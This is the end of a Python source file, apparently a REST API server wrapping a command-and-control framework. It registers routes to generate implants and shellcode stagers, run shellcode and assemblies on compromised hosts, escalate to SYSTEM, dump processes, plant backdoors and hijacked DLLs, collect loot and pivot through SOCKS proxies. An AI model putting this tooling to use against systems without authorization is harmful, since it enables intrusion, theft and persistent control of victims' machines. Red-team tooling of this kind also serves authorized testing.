                {"method": "GET", "path": "/api/implant/{id}/rportfwd/list", "description": "List reverse port forwards"},
                {"method": "POST", "path": "/api/implant/{id}/rportfwd/stop", "description": "Stop reverse port forward", "body": {"listener_id": "int"}},
            ],
        },
        {
            "name": "Implant — WireGuard (requires WG transport)",
            "endpoints": [
                {"method": "POST", "path": "/api/implant/{id}/wg/port-forward/start", "description": "Start WG port forward", "body": {"local_port": "int", "remote_address": "string"}},
                {"method": "POST", "path": "/api/implant/{id}/wg/port-forward/stop", "description": "Stop WG port forward", "body": {"forwarder_id": "int"}},
                {"method": "GET", "path": "/api/implant/{id}/wg/forwarders", "description": "List WG TCP forwarders"},
                {"method": "POST", "path": "/api/implant/{id}/wg/socks/start", "description": "Start WG SOCKS proxy", "body": {"port": "int"}},
                {"method": "POST", "path": "/api/implant/{id}/wg/socks/stop", "description": "Stop WG SOCKS proxy", "body": {"socks_id": "int"}},
                {"method": "GET", "path": "/api/implant/{id}/wg/socks-servers", "description": "List WG SOCKS servers"},
            ],
        },
        {
            "name": "Implant — DLL Hijack (Windows)",
            "endpoints": [
                {"method": "POST", "path": "/api/implant/{id}/hijack-dll", "description": "Plant a hijacked DLL", "body": {"reference_dll_path": "string", "target_path": "string", "profile_name": "string", "reference_dll_b64": "string (optional)"}},
            ],
        },
    ],
}


@_api_handler
async def api_docs(request):
    return _ok(API_DOCS)


# ═══════════════════════════════════════════════════════════════════════
# ROUTE REGISTRATION
# ═══════════════════════════════════════════════════════════════════════

def create_app() -> web.Application:
    app = web.Application()
    r = app.router

    # Index & Docs
    r.add_get("/", index)
    r.add_get("/api", index)
    r.add_get("/api/docs", api_docs)

    # Server
    r.add_get("/api/server/version", server_version)
    r.add_get("/api/server/operators", list_operators)

    # Sessions
    r.add_get("/api/sessions", list_sessions)
    r.add_get("/api/sessions/{id}", get_session)
    r.add_put("/api/sessions/{id}/name", rename_session)
    r.add_delete("/api/sessions/{id}", kill_session)
    r.add_delete("/api/sessions/{id}/interactive", close_interactive_session)

    # Session-only: services, backdoor, socks
    r.add_post("/api/sessions/{id}/services/start", session_start_service)
    r.add_post("/api/sessions/{id}/services/stop", session_stop_service)
    r.add_post("/api/sessions/{id}/services/remove", session_remove_service)
    r.add_post("/api/sessions/{id}/backdoor", session_backdoor)
    r.add_post("/api/sessions/{id}/socks/create", create_socks_proxy)
    r.add_post("/api/sessions/{id}/socks/close", close_socks_proxy)

    # Beacons
    r.add_get("/api/beacons", list_beacons)
    r.add_get("/api/beacons/{id}", get_beacon)
    r.add_put("/api/beacons/{id}/name", rename_beacon)
    r.add_delete("/api/beacons/{id}", kill_beacon)
    r.add_get("/api/beacons/{id}/tasks", list_beacon_tasks)
    r.add_get("/api/beacons/{id}/tasks/{task_id}", get_beacon_task_content)
    r.add_delete("/api/beacons/{id}/tasks/{task_id}", cancel_beacon_task)
    r.add_post("/api/beacons/{id}/open-session", open_session_from_beacon)

    # Jobs
    r.add_get("/api/jobs", list_jobs)
    r.add_get("/api/jobs/{id}", get_job)
    r.add_delete("/api/jobs/{id}", kill_job)

    # Listeners
    r.add_post("/api/listeners/mtls", start_mtls_listener)
    r.add_post("/api/listeners/wg", start_wg_listener)
    r.add_post("/api/listeners/dns", start_dns_listener)
    r.add_post("/api/listeners/http", start_http_listener)
    r.add_post("/api/listeners/https", start_https_listener)
    r.add_post("/api/listeners/stager/tcp", start_tcp_stager_listener)
    r.add_post("/api/listeners/stager/http", start_http_stager_listener)
    r.add_post("/api/listeners/stager/https", start_https_stager_listener)

    # Implant generation & builds
    r.add_post("/api/implants/generate", generate_implant)
    r.add_post("/api/implants/regenerate", regenerate_implant)
    r.add_get("/api/implants/builds", list_implant_builds)
    r.add_delete("/api/implants/builds/{name}", delete_implant_build)
    r.add_get("/api/implants/canaries", list_canaries)

    # Profiles
    r.add_get("/api/profiles", list_implant_profiles)
    r.add_post("/api/profiles", save_implant_profile)
    r.add_delete("/api/profiles/{name}", delete_implant_profile)

    # WireGuard (server-level)
    r.add_get("/api/wireguard/config", generate_wg_client_config)
    r.add_get("/api/wireguard/ip", generate_unique_wg_ip)

    # MSF / Shellcode
    r.add_post("/api/shellcode/msf-stager", generate_msf_stager)
    r.add_post("/api/shellcode/generate", generate_shellcode)
    r.add_get("/api/shellcode/compiler", get_compiler_info)
    r.add_get("/api/shellcode/encoders", list_shellcode_encoders)

    # Websites
    r.add_get("/api/websites", list_websites)
    r.add_get("/api/websites/{name}", get_website)
    r.add_delete("/api/websites/{name}", remove_website)
    r.add_post("/api/websites/{name}/content", add_website_content)
    r.add_put("/api/websites/{name}/content", update_website_content)
    r.add_delete("/api/websites/{name}/content", remove_website_content)

    # Hosts & IOCs
    r.add_get("/api/hosts", list_hosts)
    r.add_get("/api/hosts/{id}", get_host)
    r.add_delete("/api/hosts/{id}", remove_host)
    r.add_delete("/api/hosts/{id}/iocs/{ioc_id}", remove_host_ioc)

    # Loot
    r.add_get("/api/loot", list_loot)
    r.add_post("/api/loot", add_loot)
    r.add_delete("/api/loot/{id}", remove_loot)
    r.add_get("/api/loot/{id}/content", get_loot_content)

    # Monitoring
    r.add_post("/api/monitor/start", monitor_start)
    r.add_post("/api/monitor/stop", monitor_stop)

    # Pivots (server-level)
    r.add_get("/api/pivots/graph", pivot_graph)

    # ── Implant-scoped routes (session or beacon via ?type=) ──────────

    # File system
    r.add_get("/api/implant/{id}/ls", implant_ls)
    r.add_post("/api/implant/{id}/cd", implant_cd)
    r.add_get("/api/implant/{id}/pwd", implant_pwd)
    r.add_post("/api/implant/{id}/mkdir", implant_mkdir)
    r.add_post("/api/implant/{id}/rm", implant_rm)
    r.add_post("/api/implant/{id}/mv", implant_mv)
    r.add_post("/api/implant/{id}/download", implant_download)
    r.add_post("/api/implant/{id}/upload", implant_upload)

    # Processes
    r.add_get("/api/implant/{id}/ps", implant_ps)
    r.add_post("/api/implant/{id}/terminate", implant_terminate)
    r.add_post("/api/implant/{id}/process-dump", implant_process_dump)

    # Network
    r.add_get("/api/implant/{id}/ifconfig", implant_ifconfig)
    r.add_get("/api/implant/{id}/netstat", implant_netstat)
    r.add_get("/api/implant/{id}/ping", implant_ping)

    # Execution
    r.add_post("/api/implant/{id}/execute", implant_execute)
    r.add_post("/api/implant/{id}/execute-windows", implant_execute_windows)
    r.add_post("/api/implant/{id}/execute-shellcode", implant_execute_shellcode)
    r.add_post("/api/implant/{id}/execute-assembly", implant_execute_assembly)
    r.add_post("/api/implant/{id}/sideload", implant_sideload)
    r.add_post("/api/implant/{id}/spawn-dll", implant_spawn_dll)
    r.add_post("/api/implant/{id}/msf", implant_msf)
    r.add_post("/api/implant/{id}/msf-remote", implant_msf_remote)
    r.add_post("/api/implant/{id}/migrate", implant_migrate)
    r.add_post("/api/implant/{id}/run-as", implant_run_as)
    r.add_post("/api/implant/{id}/ssh", implant_run_ssh_command)

    # Privileges (Windows)
    r.add_post("/api/implant/{id}/impersonate", implant_impersonate)
    r.add_post("/api/implant/{id}/revert-to-self", implant_revert_to_self)
    r.add_post("/api/implant/{id}/make-token", implant_make_token)
    r.add_post("/api/implant/{id}/get-system", implant_get_system)
    r.add_get("/api/implant/{id}/privs", implant_get_privs)
    r.add_get("/api/implant/{id}/token-owner", implant_current_token_owner)

    # Environment
    r.add_get("/api/implant/{id}/env", implant_get_env)
    r.add_post("/api/implant/{id}/env", implant_set_env)
    r.add_delete("/api/implant/{id}/env", implant_unset_env)

    # Screenshot
    r.add_get("/api/implant/{id}/screenshot", implant_screenshot)

    # Registry (Windows)
    r.add_post("/api/implant/{id}/registry/read", implant_registry_read)
    r.add_post("/api/implant/{id}/registry/write", implant_registry_write)
    r.add_post("/api/implant/{id}/registry/create-key", implant_registry_create_key)
    r.add_post("/api/implant/{id}/registry/delete-key", implant_registry_delete_key)
    r.add_post("/api/implant/{id}/registry/subkeys", implant_registry_list_subkeys)
    r.add_post("/api/implant/{id}/registry/values", implant_registry_list_values)

    # Extensions
    r.add_post("/api/implant/{id}/extensions/register", implant_register_extension)
    r.add_post("/api/implant/{id}/extensions/call", implant_call_extension)
    r.add_get("/api/implant/{id}/extensions", implant_list_extensions)

    # Reconfigure
    r.add_post("/api/implant/{id}/reconfigure", implant_reconfigure)

    # Pivots (implant-level)
    r.add_post("/api/implant/{id}/pivot/start", start_pivot_listener)
    r.add_post("/api/implant/{id}/pivot/stop", stop_pivot_listener)
    r.add_get("/api/implant/{id}/pivot/listeners", implant_pivot_listeners)

    # Reverse port forwarding
    r.add_post("/api/implant/{id}/rportfwd/start", start_rport_fwd_listener)
    r.add_get("/api/implant/{id}/rportfwd/list", list_rport_fwd_listeners)
    r.add_post("/api/implant/{id}/rportfwd/stop", stop_rport_fwd_listener)

    # WireGuard (implant-level)
    r.add_post("/api/implant/{id}/wg/port-forward/start", wg_start_port_forward)
    r.add_post("/api/implant/{id}/wg/port-forward/stop", wg_stop_port_forward)
    r.add_get("/api/implant/{id}/wg/forwarders", wg_list_forwarders)
    r.add_post("/api/implant/{id}/wg/socks/start", wg_start_socks)
    r.add_post("/api/implant/{id}/wg/socks/stop", wg_stop_socks)
    r.add_get("/api/implant/{id}/wg/socks-servers", wg_list_socks_servers)

    # DLL hijack
    r.add_post("/api/implant/{id}/hijack-dll", implant_hijack_dll)

    return app


# ═══════════════════════════════════════════════════════════════════════
# ENTRY POINT
# ═══════════════════════════════════════════════════════════════════════

def main():
    import argparse
    parser = argparse.ArgumentParser(description="Implant Operations REST API Server")
    parser.add_argument("--host", default="127.0.0.1", help="Bind address (default: 127.0.0.1)")
    parser.add_argument("--port", type=int, default=8443, help="Bind port (default: 8443)")
    parser.add_argument("--config", default=None, help="Override operator config path")
    args = parser.parse_args()

    if args.config:
        global OPERATOR_CONFIG
        OPERATOR_CONFIG = args.config

    app = create_app()
    logger.info("Starting REST API on %s:%d (%d routes)", args.host, args.port,
                sum(1 for r in app.router.routes()))
    web.run_app(app, host=args.host, port=args.port, print=lambda msg: logger.info(msg))


if __name__ == "__main__":
    main()
